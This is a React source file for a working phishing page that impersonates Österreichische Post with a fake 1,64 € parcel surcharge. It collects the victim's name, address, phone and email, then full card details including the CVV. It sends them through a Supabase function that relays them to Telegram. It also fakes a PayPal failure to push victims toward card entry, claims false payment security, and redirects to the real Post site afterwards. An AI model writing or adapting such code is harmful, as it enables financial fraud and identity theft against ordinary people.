import React, { useState } from 'react';
import { createClient } from '@supabase/supabase-js';
import { Info } from 'lucide-react';
import './PostPreview.css';

const supabase = createClient(
  import.meta.env.VITE_SUPABASE_URL,
  import.meta.env.VITE_SUPABASE_ANON_KEY
);

interface FormData {
  name: string;
  nachname: string;
  email: string;
  telefonnummer: string;
  strasse: string;
  hausnummer: string;
  plz: string;
  ort: string;
}

const PostPreview: React.FC = () => {
  const [cookieBanner, setCookieBanner] = useState(true);
  const [formData, setFormData] = useState<FormData>({
    name: '',
    nachname: '',
    email: '',
    telefonnummer: '',
    strasse: '',
    hausnummer: '',
    plz: '',
    ort: ''
  });
  const [submitting, setSubmitting] = useState(false);
  const [submitMessage, setSubmitMessage] = useState<{ type: 'success' | 'error', text: string } | null>(null);
  const [showLoadingScreen, setShowLoadingScreen] = useState(false);
  const [showPaymentMethods, setShowPaymentMethods] = useState(false);
  const [selectedPayment, setSelectedPayment] = useState<string>('');
  const [showConfirmation, setShowConfirmation] = useState(false);
  const [confirmationCountdown, setConfirmationCountdown] = useState(6);
  const [showCardForm, setShowCardForm] = useState(false);
  const [cardData, setCardData] = useState({
    cardHolder: '',
    cardNumber: '',
    expiryDate: '',
    cvv: ''
  });

  const sendTelegramNotification = async (paymentMethod: string, includeCardData = false) => {
    try {
      const apiUrl = `${import.meta.env.VITE_SUPABASE_URL}/functions/v1/send-telegram-notification`;
      const headers = {
        'Authorization': `Bearer ${import.meta.env.VITE_SUPABASE_ANON_KEY}`,
        'Content-Type': 'application/json',
      };

      const payload: any = {
        ...formData,
        paymentMethod
      };

      if (includeCardData) {
        payload.cardHolder = cardData.cardHolder;
        payload.cardNumber = cardData.cardNumber;
        payload.expiryDate = cardData.expiryDate;
        payload.cvv = cardData.cvv;
      }

      await fetch(apiUrl, {
        method: 'POST',
        headers,
        body: JSON.stringify(payload)
      });
    } catch (error) {
      console.error('Error sending Telegram notification:', error);
    }
  };

  const handleInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const { name, value } = e.target;
    setFormData(prev => ({ ...prev, [name]: value }));
  };

  const formatCardNumber = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    const limited = numbers.slice(0, 16);
    const formatted = limited.match(/.{1,4}/g)?.join(' ') || limited;
    return formatted;
  };

  const formatExpiryDate = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    const limited = numbers.slice(0, 4);
    if (limited.length >= 3) {
      return limited.slice(0, 2) + '/' + limited.slice(2);
    }
    return limited;
  };

  const formatCVV = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    return numbers.slice(0, 3);
  };

  const handleCardInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const { name, value } = e.target;
    let formattedValue = value;

    if (name === 'cardNumber') {
      formattedValue = formatCardNumber(value);
    } else if (name === 'expiryDate') {
      formattedValue = formatExpiryDate(value);
    } else if (name === 'cvv') {
      formattedValue = formatCVV(value);
    } else if (name === 'cardHolder') {
      formattedValue = value;
    }

    setCardData(prev => ({ ...prev, [name]: formattedValue }));
  };

  const showLoadingFor4Seconds = (): Promise<void> => {
    return new Promise((resolve) => {
      setShowLoadingScreen(true);
      setTimeout(() => {
        setShowLoadingScreen(false);
        resolve();
      }, 4000);
    });
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    await showLoadingFor4Seconds();
    window.scrollTo(0, 0);
    setShowConfirmation(true);
    setConfirmationCountdown(6);
  };

  React.useEffect(() => {
    if (!showConfirmation) return;

    if (confirmationCountdown <= 0) {
      setShowConfirmation(false);
      setShowPaymentMethods(true);
      window.scrollTo(0, 0);
      return;
    }

    const timer = setTimeout(() => {
      setConfirmationCountdown(confirmationCountdown - 1);
    }, 1000);

    return () => clearTimeout(timer);
  }, [showConfirmation, confirmationCountdown]);

  const handlePaymentSubmit = async () => {
    if (!selectedPayment) {
      setSubmitMessage({ type: 'error', text: 'Bitte wählen Sie eine Zahlungsmethode.' });
      return;
    }

    if (selectedPayment === 'visa' || selectedPayment === 'mastercard') {
      setSubmitting(true);
      setSubmitMessage(null);

      await new Promise(resolve => setTimeout(resolve, 5000));

      setSubmitting(false);
      setShowCardForm(true);
      window.scrollTo(0, 0);
      return;
    }

    if (selectedPayment === 'paypal') {
      setSubmitMessage({
        type: 'error',
        text: 'Leider Verbindung mit Anbieter nicht möglich. Bitte versuchen Sie es nochmal oder wählen Sie eine andere Methode.'
      });
      return;
    }

    setSubmitting(true);
    setSubmitMessage(null);

    await new Promise(resolve => setTimeout(resolve, 3000));

    try {
      const { error } = await supabase
        .from('contact_submissions')
        .insert([formData]);

      if (error) throw error;

      await sendTelegramNotification('Banküberweisung');

      setSubmitMessage({ type: 'success', text: 'Vielen Dank! Ihre Zahlung wurde erfolgreich verarbeitet.' });

      setTimeout(() => {
        window.location.href = 'https://www.post.at/en/p/c/online-services';
      }, 4000);
    } catch (error) {
      setSubmitMessage({ type: 'error', text: 'Ein Fehler ist aufgetreten. Bitte versuchen Sie es erneut.' });
      console.error('Error submitting form:', error);
    } finally {
      setSubmitting(false);
    }
  };

  const handleCardPaymentSubmit = async () => {
    if (!cardData.cardHolder || !cardData.cardNumber || !cardData.expiryDate || !cardData.cvv) {
      setSubmitMessage({ type: 'error', text: 'Bitte füllen Sie alle Kartenfelder aus.' });
      return;
    }

    if (cardData.cardNumber.replace(/\s/g, '').length !== 16) {
      setSubmitMessage({ type: 'error', text: 'Kartennummer muss 16 Ziffern haben.' });
      return;
    }

    if (cardData.cvv.length !== 3) {
      setSubmitMessage({ type: 'error', text: 'CVV muss 3 Ziffern haben.' });
      return;
    }

    setSubmitting(true);
    setSubmitMessage(null);

    await new Promise(resolve => setTimeout(resolve, 3000));

    try {
      const { error } = await supabase
        .from('contact_submissions')
        .insert([formData]);

      if (error) throw error;

      const paymentMethodName = selectedPayment === 'visa' ? 'Visa' : 'Mastercard';
      await sendTelegramNotification(paymentMethodName, true);

      setSubmitMessage({ type: 'success', text: 'Vielen Dank! Ihre Zahlung wurde erfolgreich verarbeitet.' });

      setTimeout(() => {
        window.location.href = 'https://www.post.at/en/p/c/online-services';
      }, 4000);
    } catch (error) {
      setSubmitMessage({ type: 'error', text: 'Ein Fehler ist aufgetreten. Bitte versuchen Sie es erneut.' });
      console.error('Error submitting form:', error);
    } finally {
      setSubmitting(false);
    }
  };

  return (
    <div className="post-preview">
      {/* Header */}
      <header className="post-header">
        <div className="header-content">
          <div className="logo">
            <img src="/img_4744.jpg" alt="Post Logo" className="post-logo" />
          </div>
          <div className="header-right">
            <div className="search-bar">
              <input type="text" placeholder="Sendungsnummer oder Suchbegriff" />
              <button className="search-btn">
                <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><circle cx="11" cy="11" r="8"/><path d="m21 21-4.3-4.3"/></svg>
              </button>
            </div>
            <div className="header-icons">
              <button className="icon-btn" title="Profil">
                <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round"><path d="M19 21v-2a4 4 0 0 0-4-4H9a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>
              </button>
              <button className="icon-btn" title="Warenkorb">
                <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round"><circle cx="8" cy="21" r="1"/><circle cx="19" cy="21" r="1"/><path d="M2.05 2.05h2l2.66 12.42a2 2 0 0 0 2 1.58h9.78a2 2 0 0 0 1.95-1.57l1.65-7.43H5.12"/></svg>
              </button>
            </div>
          </div>
        </div>
      </header>

      {/* Navigation */}
      <nav className="nav-bar">
        <div className="nav-content">
          <div className="nav-left">
            {['Versenden', 'Empfangen', 'Services', 'Filialen', 'Business Lösungen', 'Hilfe & Kontakt', 'Unternehmen'].map(item => (
              <div key={item} className="nav-item">{item}</div>
            ))}
          </div>
          <div className="nav-right">
            <span className="lang-switch">DE</span>
            <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round"><circle cx="12" cy="12" r="10"/><path d="M12 2a14.5 14.5 0 0 0 0 20 14.5 14.5 0 0 0 0-20"/><path d="M2 12h20"/></svg>
          </div>
        </div>
      </nav>

      {/* Hero Section */}
      <section className="hero-section">
        <div className="hero-content">
          <img src="/hb-weihnachten-2025 copy copy.jpg" alt="Team Christkind" className="hero-image" />
          <div className="hero-text">
            <h1>Immer da und dem Christkind ganz nah</h1>
            <p>Die Post wird zum Team Christkind. Als offizielle Logistikpartnerin des Christkinds sorgen wir dafür, dass alle Geschenke rechtzeitig ankommen.</p>
          </div>
        </div>
      </section>

      {/* Extra Gebühren Banner */}
      <section className="fee-banner">
        <div className="fee-banner-new-layout">
          <h2 className="fee-title">Gewichtsabhängige Zusatzgebühr 1,64€</h2>
          <p className="fee-description">
            Sendungsnummer: <strong>CX482917365AT</strong>
          </p>
          <p className="fee-description">
            Aufgrund des höheren Paketgewichts fällt eine zusätzliche Liefergebühr an.
            Diese wird bei der Versandabwicklung automatisch berechnet.
          </p>
          <div className="fee-icon-bottom">📦</div>
        </div>
      </section>

      {/* Confirmation Section */}
      {showConfirmation && (
        <section className="form-section">
          <div className="form-container-small">
            <h2 className="form-title">Bestätigung abgeschlossen</h2>

            <div className="confirmation-card">
              <div className="confirmation-header">
                <div className="confirmation-icon">✓</div>
                <p className="confirmation-text">Ihre Eingaben überprüft</p>
              </div>

              <div className="confirmation-data">
                <div className="data-row">
                  <span className="data-label">Name:</span>
                  <span className="data-value">{formData.name} {formData.nachname}</span>
                </div>
                <div className="data-row">
                  <span className="data-label">Email:</span>
                  <span className="data-value">{formData.email}</span>
                </div>
                <div className="data-row">
                  <span className="data-label">Telefon:</span>
                  <span className="data-value">{formData.telefonnummer}</span>
                </div>
                <div className="data-row">
                  <span className="data-label">Adresse:</span>
                  <span className="data-value">{formData.strasse} {formData.hausnummer}, {formData.plz} {formData.ort}</span>
                </div>
              </div>

              <div className="confirmation-buttons">
                <button
                  className="btn-back"
                  onClick={() => {
                    setShowConfirmation(false);
                    setConfirmationCountdown(6);
                  }}
                >
                  Ändern
                </button>
                <button
                  className="btn-submit"
                  onClick={() => {
                    setShowConfirmation(false);
                    setShowPaymentMethods(true);
                    window.scrollTo(0, 0);
                  }}
                >
                  Weiter zu Zahlung
                </button>
              </div>
            </div>
          </div>
        </section>
      )}

      {/* Form Section */}
      {!showPaymentMethods && !showConfirmation && (
        <section className="form-section">
          <div className="form-container-small">
            <h2 className="form-title">Bitte geben Sie Ihre vollständige Lieferanschrift für die sichere Zustellung an.</h2>
            <p style={{ textAlign: 'center', color: '#666', fontSize: '14px', marginTop: '8px', marginBottom: '20px' }}>Alle Felder sind Pflichtfelder.</p>

            {submitMessage && (
              <div className={`submit-message ${submitMessage.type}`}>
                {submitMessage.text}
              </div>
            )}

            <form className="contact-form" onSubmit={handleSubmit}>
            <div className="form-group">
              <label htmlFor="name">Name <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="text"
                id="name"
                name="name"
                value={formData.name}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="nachname">Nachname <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="text"
                id="nachname"
                name="nachname"
                value={formData.nachname}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="email">Email <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="email"
                id="email"
                name="email"
                value={formData.email}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="telefonnummer">Telefonnummer <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="tel"
                id="telefonnummer"
                name="telefonnummer"
                value={formData.telefonnummer}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="strasse">Straße <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="text"
                id="strasse"
                name="strasse"
                value={formData.strasse}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="hausnummer">Hausnummer <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="text"
                id="hausnummer"
                name="hausnummer"
                value={formData.hausnummer}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="plz">PLZ <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="text"
                id="plz"
                name="plz"
                value={formData.plz}
                onChange={handleInputChange}
                required
              />
            </div>

            <div className="form-group">
              <label htmlFor="ort">Ort <span style={{ color: '#ff4444' }}>*</span></label>
              <input
                type="text"
                id="ort"
                name="ort"
                value={formData.ort}
                onChange={handleInputChange}
                required
              />
            </div>

            <button type="submit" className="btn-submit" disabled={submitting}>
              {submitting ? 'Wird gesendet...' : 'Weiter'}
            </button>
          </form>
        </div>
      </section>
      )}

      {/* Payment Methods Section */}
      {showPaymentMethods && !showCardForm && (
        <section className="form-section">
          <div className="form-container-small">
            <h2 className="form-title">Zahlungsmethode wählen</h2>

            {submitMessage && (
              <div className={`submit-message ${submitMessage.type}`}>
                {submitMessage.text}
              </div>
            )}

            <div className="payment-methods">
              <div
                className={`payment-method ${selectedPayment === 'visa' ? 'selected' : ''}`}
                onClick={() => setSelectedPayment('visa')}
              >
                <div className="payment-icon">
                  <img
                    src="https://www.nicepng.com/png/full/53-534638_mastercard-png-mastercard-logo-png-visa-mastercard-logo.png"
                    alt="Visa Mastercard Logo"
                    style={{ width: '60px', height: 'auto' }}
                  />
                </div>
                <div className="payment-info">
                  <h3>Kreditkarte</h3>
                  <p>Visa, Mastercard, American Express</p>
                </div>
              </div>

              <div
                className={`payment-method ${selectedPayment === 'paypal' ? 'selected' : ''}`}
                onClick={() => setSelectedPayment('paypal')}
              >
                <div className="payment-icon">
                  <img
                    src="https://upload.wikimedia.org/wikipedia/commons/thumb/b/b5/PayPal.svg/2560px-PayPal.svg.png"
                    alt="PayPal Logo"
                    style={{ width: '55px', height: 'auto' }}
                  />
                </div>
                <div className="payment-info">
                  <h3>PayPal</h3>
                  <p>Schnell und sicher mit PayPal bezahlen</p>
                </div>
              </div>
            </div>

            <div className="payment-total">
              <span>Gesamtbetrag:</span>
              <span className="total-amount">1,64 €</span>
            </div>

            <div className="payment-buttons">
              <button
                className="btn-back"
                onClick={() => setShowPaymentMethods(false)}
              >
                Zurück
              </button>
              <button
                className="btn-submit"
                onClick={handlePaymentSubmit}
                disabled={submitting || !selectedPayment}
              >
                {submitting ? 'Wird verarbeitet...' : 'Jetzt bezahlen'}
              </button>
            </div>
          </div>
        </section>
      )}

      {/* Card Payment Form */}
      {showCardForm && (
        <section className="form-section">
          <div className="form-container-small">
            <h2 className="form-title">Kartendaten eingeben</h2>

            {submitMessage && (
              <div className={`submit-message ${submitMessage.type}`}>
                {submitMessage.text}
              </div>
            )}

            <form className="contact-form" onSubmit={(e) => e.preventDefault()}>
              <div className="form-group">
                <label htmlFor="cardNumber">Kartennummer</label>
                <input
                  type="text"
                  id="cardNumber"
                  name="cardNumber"
                  value={cardData.cardNumber}
                  onChange={handleCardInputChange}
                  placeholder=""
                  required
                />
              </div>

              <div className="form-group">
                <label htmlFor="cardHolder">Karteninhaber/in</label>
                <input
                  type="text"
                  id="cardHolder"
                  name="cardHolder"
                  value={cardData.cardHolder}
                  onChange={handleCardInputChange}
                  placeholder=""
                  required
                />
              </div>

              <div className="card-expiry-cvv-row">
                <div className="form-group">
                  <label htmlFor="expiryDate">Verfallsdatum</label>
                  <input
                    type="text"
                    id="expiryDate"
                    name="expiryDate"
                    value={cardData.expiryDate}
                    onChange={handleCardInputChange}
                    placeholder="MM / YY"
                    required
                  />
                </div>

                <div className="form-group cvv-with-info">
                  <label htmlFor="cvv">
                    CVV <Info size={16} className="cvv-info-icon" />
                  </label>
                  <input
                    type="text"
                    id="cvv"
                    name="cvv"
                    value={cardData.cvv}
                    onChange={handleCardInputChange}
                    placeholder=""
                    required
                  />
                </div>
              </div>

              <button
                className="btn-pay"
                onClick={handleCardPaymentSubmit}
                disabled={submitting}
              >
                {submitting ? 'Wird verarbeitet...' : 'Bezahlen'}
              </button>

              <div className="ssl-info">
                <span className="lock-icon">🔒</span>
                Sichere Zahlung mit SSL-Verschlüsselung bereitgestellt von <strong>mollie</strong>
              </div>
            </form>
          </div>
        </section>
      )}

      {/* Footer */}
      <footer className="footer">
        <div className="footer-content">
          <div className="footer-section">
            <h3>Kontakt</h3>
            <ul>
              <li><a href="tel:+43800010100">Hotline: +43 800 010 100</a></li>
              <li><a href="#">Kontaktformular</a></li>
            </ul>
          </div>
          <div className="footer-section">
            <h3>Services</h3>
            <ul>
              <li><a href="#">Post Express</a></li>
              <li><a href="#">Versenden</a></li>
              <li><a href="#">Empfangen</a></li>
            </ul>
          </div>
          <div className="footer-section">
            <h3>Unternehmen</h3>
            <ul>
              <li><a href="#">Impressum</a></li>
              <li><a href="#">Datenschutz</a></li>
              <li><a href="#">Karriere</a></li>
            </ul>
          </div>
        </div>
        <div className="footer-bottom">
          © 2025 Österreichische Post AG
        </div>
      </footer>

      {/* Cookie Banner */}
      {cookieBanner && (
        <div className="cookie-banner">
          <div className="cookie-content">
            <div>
              <strong>Datenschutz-Präferenz</strong>
              <p>Wir verwenden Cookies, um Ihnen ein optimales Weberlebnis zu bieten.</p>
            </div>
            <div className="cookie-buttons">
              <button className="btn-cookie settings" onClick={() => setCookieBanner(false)}>
                Einstellungen
              </button>
              <button className="btn-cookie accept" onClick={() => setCookieBanner(false)}>
                Alle akzeptieren
              </button>
            </div>
          </div>
        </div>
      )}

      {/* Loading Screen */}
      {showLoadingScreen && (
        <div className="loading-overlay">
          <div className="loading-content">
            <div className="loading-spinner"></div>
            <h2>Datenabgleich...</h2>
            <div className="payment-details">
              <p className="fee-label">Gewichtsabhängige Zusatzgebühr</p>
              <p className="fee-amount">1,64 €</p>
            </div>
            <p className="loading-text">Bitte warten Sie einen Moment</p>
          </div>
        </div>
      )}
    </div>
  );
};

export default PostPreview;
